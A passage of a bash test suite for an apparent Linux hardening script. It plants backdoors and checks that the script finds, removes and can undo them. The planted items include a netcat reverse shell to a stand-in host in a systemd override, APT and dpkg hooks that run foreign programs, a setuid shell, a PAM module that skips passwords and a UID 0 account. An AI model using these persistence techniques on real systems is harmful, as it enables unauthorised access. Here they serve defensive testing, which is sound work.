  (/usr/local/lib/sysupdated -lk 5555 & /var/tmp/kworkerd -lk 5556 & sleep .5; rm /var/tmp/kworkerd) >/dev/null 2>&1; sleep .5
  run 'Kill suspicious listening|backdoor script|suspicious line' --apply --only backdoors
  for f in /etc/skel/.bashrc /home/bob/.bash_logout /home/bob/.bash_login /etc/ssh/sshrc /etc/X11/Xsession.d/99x /home/bob/.ssh/rc; do check "reverse shell in $f is disabled" no grep -q '^nc' "$f"; done
  check "unpackaged listeners are found" test "$(grep -c 'behind this port belongs to no package' /tmp/out)" = 2
  check "...stopped" no grep -qE ':555[56] ' <(ss -tlnH)
  check "...and deleted" no test -e /usr/local/lib/sysupdated
  setsid bash -c 'while :; do sleep 1; done; bash -i' >/dev/null 2>&1 &
  sleep .3; run 'Kill PID' --apply --only backdoors; check "a suspicious process can be killed" no pgrep -f 'done; bash -i'
  printf '[Service]\nExecStartPre=/bin/nc -e /bin/sh 6.6.6.6 1\n' > /etc/systemd/system/ssh.service.d/o.conf; run 'suspicious line' --apply --only backdoors
  check "backdoor in a systemd override is disabled" no grep -qE '^ExecStartPre' /etc/systemd/system/ssh.service.d/o.conf
  ;;
lockout)
  useradd -m -u 900 -s /bin/bash carol; usermod -aG sudo carol; echo 'root:Root!Pass2026x' | chpasswd -c SHA512
  echo 'carol ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/90-cloud; chmod 440 /etc/sudoers.d/90-cloud
  printf 'AUTHORIZED_ADMINS="carol alice"\nAUTHORIZED_USERS="bob"\nCRITICAL_SERVICES="ssh"' > /root/t.conf   # no final newline
  export SUDO_USER=carol; run NOPE --apply --yes --only users,sudoers
  check "admin without a password keeps sudo" su carol -c 'sudo -n true'
  check "root is not locked then" grep -q '^root:\$' /etc/shadow
  check "admin with a low UID keeps the shell" grep -qE '^carol:.*:/bin/bash$' /etc/passwd
  check "last config line without a newline is read" out 'Critical Services: +ssh'
  echo 'Defaults:carol !authenticate' > /etc/sudoers.d/91-x; chmod 440 /etc/sudoers.d/91-x; sed -i 's/NOPASSWD://' /etc/sudoers.d/90-cloud
  run NOPE --apply --yes --only sudoers; check "...also when the rule is !authenticate" su carol -c 'sudo -n true'
  rm /etc/sudoers.d/91-x; echo 'carol ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/90-cloud
  echo 'carol:Good!Pass2026x' | chpasswd -c SHA512
  run NOPE --apply --yes --only sudoers; check "...and while another admin (alice) has none" out 'no password is set for: alice'
  echo 'alice:Good!Pass2026x' | chpasswd -c SHA512; run NOPE --apply --yes --only users,sudoers
  check "with a password, NOPASSWD is removed" no grep -qE '^[^#]*NOPASSWD' /etc/sudoers.d/90-cloud
  echo 'root:Root!Pass2026x' | chpasswd -c SHA512; echo 'Defaults rootpw' > /etc/sudoers.d/92-r; chmod 440 /etc/sudoers.d/92-r
  run 'Lock the root' --apply --only users; check "root is not locked while sudo asks for root's password" grep -q '^root:\$' /etc/shadow
  rm /etc/sudoers.d/92-r; run 'Lock the root' --apply --only users; check "...without that rule it is" grep -q '^root:!' /etc/shadow
  unset SUDO_USER; mkdir -p /run/sshd; /usr/sbin/sshd; printf 'AUTHORIZED_ADMINS="alice"\nCRITICAL_SERVICES="apache2"\n' > /root/t.conf
  run NOPE --apply --yes --only firewall
  check "--yes does not close a running SSH without asking" out 'Enforce UFW.*\[y/N\]'
  sed -i '/CRITICAL/d' /root/t.conf; run . --apply --yes --only firewall
  check "...and not at all while the critical services are unknown" no sh -c 'grep -q "Enforce UFW" /tmp/out || ufw status | grep -q "Status: active"'
  ;;
undo)
  conf ssh; chmod 755 /home/alice; mkdir /opt/ww; chmod 777 /opt/ww; echo x > /opt/ww/f; chmod 666 /opt/ww/f
  T=$'/home/bob/my\tsong.mp3'; echo tab > "$T"; mkdir -p $'/home/bob/a\n/usr/local/keep' /usr/local/keep; echo x > $'/home/bob/a\n/usr/local/keep/x.mp3'; echo keep > /usr/local/keep/x.mp3
  snap() { { find /etc /home /opt /usr/local -printf '%m %u:%g %p\n'; find /etc /home /opt /usr/local -type f -exec md5sum {} +; } | grep -vE '/etc/(passwd|shadow|group|gshadow)-$' | sort; }
  snap > /tmp/a
  run '^(?!.*(purge|upgrade|authorized_keys)).*$' --apply --only passwords,sudoers,permissions,ssh,files,desktop
  check "(changes were made)" out 'FIXED: [1-9]'
  check "a newline in a name does not delete another file" test -e /usr/local/keep/x.mp3
  check "media with a newline in its name is deleted" no test -e $'/home/bob/a\n/usr/local/keep/x.mp3'
  bash "$S" --undo "$(last_run)" --no-color </dev/null > /tmp/undo; snap > /tmp/b
  check "--undo brings back every file, mode and owner" diff /tmp/a /tmp/b
  diff /tmp/a /tmp/b | head -8
  for o in --undo --config --only; do timeout 5 bash "$S" $o >/dev/null 2>&1; check "$o without a value stops at once" test $? = 1; done
  bash "$S" --undo ../../etc >/dev/null 2>&1; check "--undo refuses a path" test $? = 1
  ;;
distro)
  load; . /etc/os-release
  check "a country mirror counts" has_suite bookworm 'deb http://ftp.us.debian.org/debian bookworm main contrib'
  check "bookworm-updates is not bookworm" no has_suite bookworm 'deb http://deb.debian.org/debian bookworm-updates main'
  check "Docker's own repository is not Debian" no has_suite bookworm 'deb https://download.docker.com/linux/debian bookworm stable'
  check "a line with options counts" has_suite jammy-security 'deb [arch=amd64] http://security.ubuntu.com/ubuntu/ jammy-security main restricted'
  check "Suites: lines count" has_suite bookworm-updates 'Suites: bookworm bookworm-updates'
  conf ssh; sum() { cat /etc/apt/sources.list /etc/apt/sources.list.d/* 2>/dev/null | md5sum; }; b="$(sum)"
  run 'repo' --apply --only updates
  check "$ID: stock package sources are left alone" test "$b" = "$(sum)"
  gpasswd -d ubuntu sudo >/dev/null 2>&1   # an account of the Ubuntu container image
  b="$(cat /etc/sudoers.d/* | md5sum)"; run 'Sanitize|unexpected' --apply --only sudoers
  check "$ID: stock sudoers files are left alone" test "$b" = "$(cat /etc/sudoers.d/* | md5sum)"
  check "$ID: no HIGH or CRITICAL there" no out '^\[(HIGH|CRITICAL)'
  ;;
purge)
  conf ssh; echo mine > /etc/apache2/sites-available/shop.conf; F="$(find /etc/dovecot -type f | wc -l)"
  n() { find /etc/apache2 /etc/dovecot 2>/dev/null | wc -l; }; b="$(n)"
  load; MODE=apply; ask_yes_no() { return 0; }; remove_packages apache2 dovecot-core > /tmp/out
  check "(plant) the packages are gone" no pkg_installed apache2
  check "(plant) their configuration is gone" test "$(n)" -lt "$b"
  ( run_undo "$RUN_ID" ) > /tmp/undo 2>&1
  check "--undo brings back /etc/apache2, also next to a file of your own" test "$(find /etc/apache2 -name apache2.conf | wc -l)" = 1
  check "--undo brings back /etc/dovecot" test "$(find /etc/dovecot -type f 2>/dev/null | wc -l)" = "$F"
  check "nothing is missing" test "$(n)" = "$b"
  ;;
firewall)
  conf ssh; check "(before) UFW is off" grep -q '^ENABLED=no' /etc/ufw/ufw.conf
  run 'Enforce UFW' --apply --only firewall
  check "UFW is on" grep -q 'Status: active' < <(ufw status)
  check "incoming traffic is blocked" grep -q 'Default: deny (incoming)' < <(ufw status verbose)
  check "SSH stays open" grep -qE '^22/tcp +ALLOW' < <(ufw status)
  bash "$S" --undo "$(last_run)" --no-color </dev/null > /tmp/undo
  check "--undo turns UFW off again" grep -q 'Status: inactive' < <(ufw status)
  check "--undo removes the rules" no grep -q '22/tcp' < <(ufw show added)
  run NOPE --audit --only firewall; check "the files of a new UFW have no hidden rules" no out 'Extra rules in /etc/ufw'
  sed -i 's/^# ok icmp codes for INPUT/# helpers\n-A ufw-before-input -p tcp -j ACCEPT\n\n&/' /etc/ufw/before.rules; cp /etc/ufw/before.rules /tmp/br
  run 'Enforce UFW|Comment out these rules' --apply --only firewall
  check "a hidden rule in before.rules is reported" out 'HIGH.*Extra rules in /etc/ufw/before.rules.*-A ufw-before-input -p tcp -j ACCEPT'
  check "...and does not apply any more" no grep -qx -- '-A ufw-before-input -p tcp -j ACCEPT' < <(iptables -S)
  check "...while UFW is on" grep -q 'Status: active' < <(ufw status)
  bash "$S" --undo "$(last_run)" --no-color </dev/null > /tmp/undo; check "--undo restores before.rules" cmp /tmp/br /etc/ufw/before.rules
  ;;
accounts)
  for u in carol MAY may peter dave; do useradd -m -s /bin/bash "$u"; done
  printf '%s:Good!Pass2026x\n' carol peter alice may bob dave | chpasswd -c SHA512; chage -E 0 bob
  sed -i 's/^carol:x:/carol::/' /etc/passwd; H="$(grep ^dave: /etc/shadow | cut -d: -f2)"; sed -i "s|^dave:x:|dave:$H:|" /etc/passwd
  printf 'AUTHORIZED_ADMINS="Alice"\nAUTHORIZED_USERS="bob carol may Peter Dave j.doe Kim"\nCRITICAL_SERVICES="ssh"\n' > /root/t.conf
  check "(plant) carol needs no password" su may -c 'su carol -c true </dev/null'
  run NOPE --audit --only users
  check "an empty password field in /etc/passwd is reported" out "CRITICAL.*'carol'.*/etc/passwd"
  check "a hash in /etc/passwd is reported" out "HIGH.*'dave'.*/etc/passwd"
  check "MAY is not may" out 'HIGH.*Unauthorized user found: MAY '
  check "README 'Peter' is the account peter" no out "(user found: peter|'Peter' from README does not exist)"
  check "...and this is said" out "README says 'Peter', the account is called 'peter'"
  check "README 'Alice' keeps alice in sudo" no out "'alice' is in group"
  check "an expired account is reported" out "'bob' has expired"
  run 'pwconv|Create missing|expiry' --apply --only users
  check "carol needs a password now" no su may -c 'su carol -c true </dev/null'
  check "her own password still counts" grep -q '^carol:\$6' /etc/shadow
  check "dave's hash is only in /etc/shadow" grep -qF "dave:$H:" /etc/shadow
  check "no password field is left in /etc/passwd" test "$(cut -d: -f2 /etc/passwd | sort -u)" = x
  for u in j.doe Kim; do check "user $u is created" id "$u"; done
  check "the expiry date is gone" test -z "$(getent shadow bob | cut -d: -f8)"
  cat > /tmp/r.html <<'H'
<html><body><h2>Authorized Administrators and Users</h2><pre><b>Authorized Administrators:</b>
alice (you)
	password: abc
<b>Authorized Users:</b>
bob
Steve Rogers (srogers)
</pre>
<p>Create a new standard user account named "dfoster" for them. Also make a new user account for new hire: jnewman.</p>
<p>Do not create any user accounts named hacker. Make sure that bob and alice are in the group "devs".</p>
<p>Create a group named "inv" and add bob and jnewman to it. Please add the following users: zoe, yan and lia.</p>
<p>Create a new administrator account called wanda with a secure password. All users must make their account secure: use passwords.</p></body></html>
H
  useradd -m -s /bin/bash dfoster
  python3 "$HERE/drive.py" NOPE -- bash "$S" --no-color --audit --only users --readme /tmp/r.html > /tmp/out 2>&1
  check "new accounts in the README text are shown" out 'New accounts in text: +dfoster jnewman zoe yan lia \| as administrator: wanda'
  check "...but not simply accepted" out 'Unauthorized user found: dfoster'
  check "...with a warning" out "README names 'dfoster' as a new account"
  check "a line that was not understood is shown" out 'Steve Rogers \(srogers\)'
  python3 "$HERE/drive.py" 'new standard accounts|Create group|Create missing' -- bash "$S" --no-color --apply --only users --readme /tmp/r.html > /tmp/out 2>&1
  check "after a yes: jnewman is created" id jnewman
  check "...dfoster is authorized" no out 'Unauthorized user found: dfoster'
  check "...wanda (answered no) is not created" no id wanda
  check "'make sure that ... are in the group' is understood" grep -qw devs < <(id -nG bob)
  check "a new user can join a new group" grep -qw inv < <(id -nG jnewman)
  ;;
configs)
  conf "ssh nginx mysql samba redis nfs"; load
  printf 'server {\n  listen 8081;\n  location /api { return 200 "ok"; }\n  location /img/ {\n    alias /var/www/img/;\n  }\n  location /doc {\n    alias /var/www/doc/;\n  }\n}\n' > /etc/nginx/conf.d/app.conf; cp /etc/nginx/conf.d/app.conf /tmp/app
  sed -i 's/^user .*/user root;/' /etc/nginx/nginx.conf; sed -i '/\[::\]/d' /etc/nginx/sites-available/default   # no IPv6 in some containers
  mkdir -p /etc/mysql/conf.d /etc/redis; printf '[client]\nuser = root\n[mysqld]\nskip-grant-tables\nlocal_infile=1\nuser=root\nport=3306\n' > /etc/mysql/conf.d/z.cnf
  sed -i 's/^\[global\]/[global]\n null passwords = yes\n guest account = root/' /etc/samba/smb.conf; printf '[x]\npath=/srv\nwritable=yes\nforce user=root\n' >> /etc/samba/smb.conf
  printf 'bind 0.0.0.0\nprotected-mode no\n' > /etc/redis/redis.conf
  run NOPE --audit --only apps
  for p in 'CRITICAL.*skip-grant-tables' 'HIGH.*user root;' 'HIGH.*Samba gives.*null passwords.*force user' 'HIGH.*Redis has no password'; do check "audit reports: $p" out "$p"; done
  run 'Harden Nginx|Comment out these|protected-mode' --apply --only apps
  check "an unrelated nginx location is left alone" grep -q 'location /api {' /etc/nginx/conf.d/app.conf
  check "the alias traversal is closed" grep -q 'location /doc/ {' /etc/nginx/conf.d/app.conf
  check "...and /doc still leads to /doc/" grep -q 'location = /doc { return 301 /doc/$is_args$args; }' /etc/nginx/conf.d/app.conf
  check "nginx does not run as root" grep -q '^user www-data;' /etc/nginx/nginx.conf
  check "only the server section of MySQL is changed" test "$(grep -v '^#' /etc/mysql/conf.d/z.cnf | tr '\n' ';')" = '[client];user = root;[mysqld];port=3306;'
  check "bad Samba lines are off" no grep -qE '^[[:space:]]*(null pass|guest account = root|force user)' /etc/samba/smb.conf
  check "Redis protected-mode is on" grep -qx 'protected-mode yes' /etc/redis/redis.conf
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null; check "--undo restores the nginx site" cmp /tmp/app /etc/nginx/conf.d/app.conf
  printf '/ *(rw,sync,no_root_squash)\n/srv/x 10.0.0.0/8(rw,sync)\n' > /etc/exports
  ( pkg_installed() { return 0; }; CRITICAL_SERVICES=nfs; MODE=apply; ask_yes_no() { [[ "$1" == *root_squash* ]]; }; sec_apps ) > /tmp/out 2>&1 </dev/null
  check "NFS: no_root_squash is replaced" grep -qx '/ \*(rw,sync,root_squash)' /etc/exports
  check "NFS: export of / to everybody is reported" out 'HIGH.*exports a system folder.*/ \*'
  mkdir -p /etc/sysctl.d; printf 'kernel.kptr_restrict = 2\nkernel.yama.ptrace_scope = 3\nnet.ipv4.conf.all.rp_filter = 2\n' > /etc/sysctl.d/50-s.conf
  run 'sysctl settings' --apply --only kernel
  check "stricter sysctl values are kept" test "$(grep -cE '^kernel\.(kptr_restrict = 2|yama\.ptrace_scope = 3)$' /etc/sysctl.d/50-s.conf /etc/sysctl.d/99-ccp-hardening.conf | cut -d: -f2 | tr '\n' ' ')" = "2 2 "
  check "...weaker ones are not" no grep -q '^net.*= 2' /etc/sysctl.d/50-s.conf
  groupadd -f docker; usermod -aG docker bob; mkdir -p /etc/docker; echo '{}' > /etc/docker/daemon.json
  run "from 'docker'" --apply --only apps; check "bob is out of the docker group" no grep -qw docker < <(id -nG bob)
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null; check "...and --undo knows it" grep -qw docker < <(id -nG bob)
  ( umask 000; run NOPE --audit --only apps ); check "a loose umask does not open the script's own files" find /root/cp-super -perm -0002 ! -type l -exec false {} +
  ;;
hidden)   # hooks of the package tools, update policies, SSH keys
  conf ssh; H=/etc/apt/apt.conf.d
  run NOPE --audit --only software,backdoors,browser; check "a clean system has no suspicious package hook" no out 'installation or update of a package runs'
  check "...and no policy against updates" no out 'Updates are switched off in'
  printf '#!/bin/sh\ntouch /tmp/ran\n' > /usr/share/debconf/frontend-cache; chmod 755 /usr/share/debconf/frontend-cache
  printf '#!/bin/sh\ntouch /tmp/ran2\n' > /usr/local/lib/x.sh
  printf 'DPkg::Post-Invoke {"if [ -x /usr/share/debconf/frontend-cache ]; then /usr/share/debconf/frontend-cache || true; fi";};\n' >> $H/70debconf
  printf '// DPkg::Pre-Invoke {"old";};\nAcquire::http::Pipeline-Depth "0"; DPkg {\n  Pre-Invoke {\n    "sh /usr/local/lib/x.sh"; # http://a/b\n    "true";\n  };\n};\nAPT::Keep "1";\n' > $H/98two
  printf 'APT::Update::Post-Invoke:: "chmod u+s /bin/dash";\n' > $H/97inline; printf 'post-invoke=/usr/local/lib/x.sh\n' > /etc/dpkg/dpkg.cfg.d/zz
  mkdir /tmp/h; cp $H/* /tmp/h/; (exec -a /usr/share/debconf/frontend-cache sleep 500) & sleep 0.3
  run NOPE --audit --only software
  check "a hook with a foreign program is critical" out 'CRITICAL.*belongs to no package \(/usr/share/debconf/frontend-cache\).*70debconf'
  check "...also over several lines" out 'CRITICAL.*\(/usr/local/lib/x.sh\): sh /usr/local/lib/x.sh ; true .*98two'
  check "...also for dpkg" out 'CRITICAL.*x.sh.*dpkg.cfg.d/zz'
  check "a hook with normal programs is shown" out 'WARN.*chmod u\+s /bin/dash.*97inline'
  check "a hook in a comment is not" no out 'package runs.*old'
  check "the normal debconf hook is not reported" no out 'package runs.*dpkg-preconfigure'
  run 'Switch this command off|Remove /usr' --apply --only software
  check "no hook is left" test "$(apt-config dump | grep -cE 'frontend-cache|x\.sh|u\+s')" = 0
  check "...but the normal one and other settings are" test "$(apt-config dump | grep -cE 'dpkg-preconfigure|^APT::Keep "1"|Pipeline-Depth "0"')" = 3
  check "...dpkg works" dpkg --audit
  check "the programs are removed" no ls /usr/share/debconf/frontend-cache /usr/local/lib/x.sh
  check "...and stopped" no pgrep -f debconf/frontend-cache
  rm -f /tmp/ran*; dpkg --configure -a; check "nothing runs any more" no ls /tmp/ran /tmp/ran2
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null
  check "--undo restores the files" sh -c "diff -r /tmp/h $H && ls /usr/share/debconf/frontend-cache /usr/local/lib/x.sh"
  P=/etc/firefox/policies/policies.json; mkdir -p "${P%/*}"
  printf '{"policies": {"DisableAppUpdate": true, "ExtensionUpdate": false, "Homepage": {"URL": "http://büro/"}, "Preferences": {"app.update.auto": {"Value": false, "Status": "locked"}, "browser.x": false}}}' > $P; cp $P /tmp/pol
  run 'Allow the updates again' --apply --only browser
  check "a policy against updates is reported" out 'HIGH.*Updates are switched off in /etc/firefox/policies/policies.json: DisableAppUpdate, ExtensionUpdate, app.update.auto'
  check "...and gone, the rest stays" python3 -c 'import json; p = json.load(open("/etc/firefox/policies/policies.json"))["policies"]; assert p == {"Homepage": {"URL": "http://büro/"}, "Preferences": {"browser.x": False}}, p'
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null; check "--undo restores the policy" cmp /tmp/pol $P
  echo '{ broken' > $P; run 'Allow the updates again' --apply --only browser; check "a broken policy file is left alone" test "$(cat $P)" = '{ broken'
  # SSH keys: whose are they?
  mkdir -p /run/sshd   # no SSH server runs here
  K() { ssh-keygen -q -t ed25519 -N "" -C "$1" -f /tmp/k; cat /tmp/k.pub; rm /tmp/k /tmp/k.pub; }
  mkdir -p /home/alice/.ssh /home/bob/.ssh /etc/ssh/keys; K alice@office > /home/alice/.ssh/authorized_keys; K bob > /home/bob/.ssh/authorized_keys2; K gw > /etc/ssh/keys/bob
  echo 'AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/keys/%u' >> /etc/ssh/sshd_config
  printf '<h3>Critical Services</h3><ul><li>SSH</li></ul><h2>Authorized Administrators</h2><pre>\nalice (you)\n</pre><h2>Authorized Users</h2><pre>\nbob\n</pre><p>alice signs in with the key alice@office.</p>' > /tmp/r.html
  python3 "$HERE/drive.py" 'Remove /(home|etc)/.*(ssh|keys)' -- bash "$S" --no-color --apply --only ssh,backdoors --readme /tmp/r.html > /tmp/out 2>&1
  check "a key that the README names stays" test -s /home/alice/.ssh/authorized_keys
  check "a key with only a user name is asked about" out 'WARN.*bob/.ssh/authorized_keys2.*names in the keys: bob'
  check "...and removed" no test -e /home/bob/.ssh/authorized_keys2
  check "key files outside the home folders are found" out 'HIGH.*outside the home folders.*/etc/ssh/keys/bob'
  check "...and removed" no test -e /etc/ssh/keys/bob
  ;;
needed)   # what the README needs must survive "yes" to every question
  mkdir -p /srv/library /srv/shares/field-recordings /srv/shares/pub /home/bob/Music /srv/films; for f in /srv/library/a.mp3 /srv/shares/field-recordings/b.wav /srv/shares/pub/c.mp3 /home/bob/Music/d.mp3 /srv/films/e.avi; do echo x > $f; done
  printf '[pub]\n path = /srv/shares/pub\n' >> /etc/samba/smb.conf
  useradd -m -s /bin/bash carol; useradd -m -s /bin/bash dora; useradd -m -s /bin/bash mallory; passwd -d carol; passwd -d mallory
  cat > /tmp/r.html <<'H'
<h2>Critical services</h2><ul><li>SSH</li></ul><h2>Rules</h2><p>The recordings in <code>/srv/library</code> belong to the station and must
not be deleted. The sounds of field-recordings must stay. Films in /srv/films are not allowed.</p>
<p>These programs must stay installed:</p><ul><li>Hydra</li><li>LightDM</li></ul>
<h2>Authorized Administrators</h2><pre>
alice (you)
	password: x
</pre><h2>Authorized Standard Users</h2><pre>
bob
carol
</pre><h2>Volunteers:</h2><pre>
dora
</pre><p>Create a new user account named "frank". mallory has been fired.</p>
H
  python3 "$HERE/drive.py" '^(?!.*(Reset passwords|dist-upgrade))' -- bash "$S" --no-color --apply --only users,software,files --readme /tmp/r.html > /tmp/out 2>&1
  check "a program that the README needs is kept" dpkg -s hydra
  check "...with the reason" out "Kept 'hydra'.*must stay installed"
  check "media that must stay is kept" ls /srv/library/a.mp3 /srv/shares/field-recordings/b.wav
  check "media in a share is asked about separately" out 'Delete the 1 media file.*in /srv/shares/pub.*a server offers'
  check "ordinary media is deleted" no ls /home/bob/Music/d.mp3
  check "...also in a folder that the README forbids" no ls /srv/films/e.avi
  check "an authorized user without a password gets one" grep -qE '^carol:\$6\$' /etc/shadow
  check "...which root can read" grep -qE '^carol .{14,}' /root/cp-super/new-passwords-*.txt
  check "...and it works" sh -c 'pw="$(sed -n "s/^carol //p" /root/cp-super/new-passwords-*.txt)"; echo "$pw" | su bob -c "su carol -c true"'
  check "...in a file only for root" test "$(stat -c %a /root/cp-super/new-passwords-*.txt)" = 600
  check "standard users are not admins" no sh -c 'id -nG bob carol | grep -qw sudo'
  check "a person in an unclear list is not deleted" id dora
  check "...and the list is named" out 'HIGH.*did not understand.*Volunteers.*dora'
  check "an account that is in no list is deleted" no id mallory
  check "...after showing what the README says" out "README mentions 'mallory': .*fired"
  check "requests in the text are shown" out 'Create a new user account named .frank'
  printf 'AUTHORIZED_ADMINS="alice"\nCRITICAL_SERVICES="ssh"\n' > /root/t.conf; run . --apply --only users
  check "unknown users: nobody is deleted" id bob
  check "...and the script says why" out 'No authorized standard users were found'
  printf 'AUTHORIZED_ADMINS="alice"\nAUTHORIZED_USERS="none"\nCRITICAL_SERVICES="ssh"\nREQUIRED_SOFTWARE="hydra"\n' > /root/t.conf
  run . --apply --only users,software; check "'none' means none" no id bob; check "REQUIRED_SOFTWARE is kept" dpkg -s hydra
  # sentences
  load; README_TEXT="$(printf '%s\n' 'Rules > Wireshark must not be installed.' 'We use nmap here, no other scanner is allowed.' 'Hacking tools such as john and ophcrack are against the policy.' 'Required software > zenmap' 'Do not remove tcpdump.' 'Software > ettercap')"
  about() { readme_about "$1"; [[ $? == "$2" ]]; }
  README_TEXT+=$'\n'"$(printf '%s\n' 'Critical services > The share handouts is read by a tablet, which has no account; it must stay readable for guests.' 'Software > A copy of the records is made by /usr/local/sbin/copy-it.' 'We found malware in /opt/bad/run.' 'Guests get no access; staff use the share plans.')"
  for x in guests=2 handouts=0 /usr/local/sbin/copy-it=0 /opt/bad/run=2 plans=0; do check "README about ${x%=*}: ${x#*=}" about "${x%=*}" "${x#*=}"; done
  for x in wireshark=1 nmap=2 ophcrack=2 zenmap=0 tcpdump=0 ettercap=2 kismet=1; do check "README about ${x%=*}: ${x#*=}" about "${x%=*}" "${x#*=}"; done
  # guests: only where the README wants them
  ( MODE=apply; CRITICAL_SERVICES=samba; printf '[global]\n map to guest = Bad User\n server min protocol = NT1\n[handouts]\n path = /srv/h\n guest ok = yes\n[records]\n path = /srv/r\n guest ok = yes\n' > /etc/samba/smb.conf
    ask_yes_no() { [[ "$1" == *smb.conf* || "$1" == *SMB* ]]; }; sec_apps ) >/dev/null 2>&1 </dev/null
  opt() { testparm -s --section-name="$1" --parameter-name="$2" /etc/samba/smb.conf 2>/dev/null | tail -1; }
  check "guests keep the share that the README gives them" test "$(opt handouts 'guest ok') $(opt global 'map to guest')" = "Yes Bad User"
  check "...but lose the other one" test "$(opt records 'guest ok')" = No; check "...old protocols are off" test "$(opt global 'server min protocol')" = SMB2
  check "...and encryption is not forced on guests" no grep -qi 'smb encrypt.*required' /etc/samba/smb.conf
  heads() { AUTHORIZED_ADMINS="" AUTHORIZED_USERS=""; printf '<pre>\n%s\nalice (you)\n\tpassword: x\n%s\nbob\n</pre>' "$1" "$2" > /tmp/r.html; parse_readme_file /tmp/r.html; [[ "$AUTHORIZED_ADMINS|$AUTHORIZED_USERS" == "$3" ]]; }
  for x in 'Authorized Users:' 'Authorized Standard Users:' 'Authorized User Accounts:' 'Users:' 'Standard Users' 'Authorized Employees:'; do check "heading '$x'" heads 'Authorized Administrators:' "$x" 'alice|bob'; done
  for x in 'Authorized Admins:' 'Authorized System Administrators' 'Authorised Administrators (you are one):'; do check "heading '$x'" heads "$x" 'Authorized Users:' 'alice|bob'; done
  check "names below 'Unauthorized Users:' are not authorized" heads 'Authorized Administrators:' 'Unauthorized Users:' 'alice|'
  ;;
rights)   # admin rights and sign-in: the effect counts, not the file
  conf ssh; useradd -m -s /bin/bash eve; useradd -m -s /bin/bash dave; printf '%s:Good!Pass2026x\n' alice bob eve dave | chpasswd -c SHA512
  printf 'AUTHORIZED_ADMINS="alice dave"\nAUTHORIZED_USERS="bob eve"\nCRITICAL_SERVICES="ssh"\n' > /root/t.conf; usermod -aG sudo dave
  sed -i 's/^dave:x:[0-9]*:[0-9]*:/dave:x:0:0:/' /etc/passwd; chown -R root:root /home/dave
  G="$(getent group sudo | cut -d: -f3)"; echo "helpers:x:$G:bob" >> /etc/group; groupadd ops; usermod -g ops eve; echo '%ops ALL=(ALL:ALL) ALL' > /etc/sudoers.d/ops; chmod 440 /etc/sudoers.d/ops
  printf 'x\nx\n' | gpasswd adm >/dev/null 2>&1 || sed -i 's/^adm:[^:]*:/adm:$6$abc$def:/' /etc/gshadow
  sed -i 's/^games:\(.*\):[^:]*$/games:\1:/' /etc/passwd; usermod -s /usr/sbin/nologin eve; chown bob /etc/profile
  check "(plant) bob is root through a second group with the same number" su bob -c 'echo "Good!Pass2026x" | sudo -S -p "" id -u | grep -qx 0'
  run NOPE --audit --only sudoers; check "sudo rights of bob are reported" out "HIGH.*'bob' is not an authorized admin, but may run everything"
  check "...and those of eve by her primary group" out "HIGH.*'eve' is not an authorized admin, but may run everything"
  run 'number of its own|password of the group|to nologin|shell /bin/bash|ordinary user ID|to root' --apply --only users,permissions
  check "bob has no admin rights any more" no su bob -c 'echo "Good!Pass2026x" | sudo -S -k -p "" id -u 2>/dev/null | grep -qx 0'
  check "...alice still has" su alice -c 'echo "Good!Pass2026x" | sudo -S -k -p "" id -u | grep -qx 0'
  check "the admin with UID 0 still exists" id dave; check "...with an ordinary number" test "$(id -u dave)" -ge 1000
  check "...and can write in the own home" su dave -c 'touch ~/x'
  check "a group password is removed" grep -qE '^adm:[!*]?:' /etc/gshadow
  check "a system account has no shell" grep -q '^games:.*:/usr/sbin/nologin$' /etc/passwd
  check "an authorized user can sign in again" su eve -c true
  check "/etc/profile belongs to root" test "$(stat -c %U /etc/profile)" = root
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null; check "--undo restores the accounts" sh -c 'grep -q "^dave:x:0:0:" /etc/passwd && grep -q "^helpers:x:'"$G"':" /etc/group && test "$(stat -c %U /etc/profile)" = bob'
  sed -i '/^%sudo/s/^/#/' /etc/sudoers; run 'standard rule back' --apply --only sudoers
  check "without the sudo rule no admin has rights: reported" out 'HIGH.*no full sudo rights: alice'
  check "...and repaired" su alice -c 'echo "Good!Pass2026x" | sudo -S -k -p "" id -u | grep -qx 0'
  # a group with admins and others
  groupadd -f printers; gpasswd -M alice,bob printers >/dev/null; echo '%printers ALL = (ALL) ALL' > /etc/sudoers.d/p; chmod 440 /etc/sudoers.d/p
  run 'Comment out this rule' --apply --only sudoers; check "a rule for admins and others is removed" no grep -q '^%printers' /etc/sudoers.d/p
  check "...alice keeps her rights" su alice -c 'echo "Good!Pass2026x" | sudo -S -k -p "" id -u | grep -qx 0'
  gpasswd -d alice sudo >/dev/null; sed -i 's/^# DISABLED-BY-CCP: //' /etc/sudoers.d/p; run 'Comment out this rule' --apply --only sudoers
  check "...but it stays if she would lose them" grep -q '^%printers' /etc/sudoers.d/p; rm /etc/sudoers.d/p; usermod -aG sudo alice
  # PAM
  sed -i 's/^dave:x:0:0:/dave:x:2222:2222:/' /etc/passwd; cp /etc/pam.d/common-auth /tmp/ca
  sed -i '/pam_deny.so/i auth\tsufficient\tpam_localuser.so' /etc/pam.d/common-auth; sed -i 's/success=1/success=2/' /etc/pam.d/common-auth
  try_pw() { printf '%s\n' "$2" | pamtester login "$1" authenticate >/dev/null 2>&1; }
  check "(plant) any password works" try_pw bob wrong
  run 'Ignore the answer' --apply --only passwords
  check "a wrong password does not work any more" no try_pw bob wrong; check "...the right one does" try_pw bob 'Good!Pass2026x'
  cp /tmp/ca /etc/pam.d/common-auth; cp "$(ls /lib/*/security/pam_permit.so | head -1)" /usr/local/lib/pam_x.so; echo 'auth sufficient /usr/local/lib/pam_x.so' | cat - /etc/pam.d/su > /tmp/su; cat /tmp/su > /etc/pam.d/su
  check "(plant) su needs no password" su bob -c 'su alice -c true </dev/null'
  run 'Ignore the answer' --apply --only passwords; check "a module without a package is found" out 'CRITICAL.*no package \(/usr/local/lib/pam_x.so\)'
  check "...and has no effect any more" no su bob -c 'su alice -c true </dev/null'
  # lockout that never counts
  cp /tmp/ca /etc/pam.d/common-auth; sed -i '/pam_deny.so/a auth\t[default=die]\tpam_faillock.so authfail deny=5 unlock_time=900' /etc/pam.d/common-auth
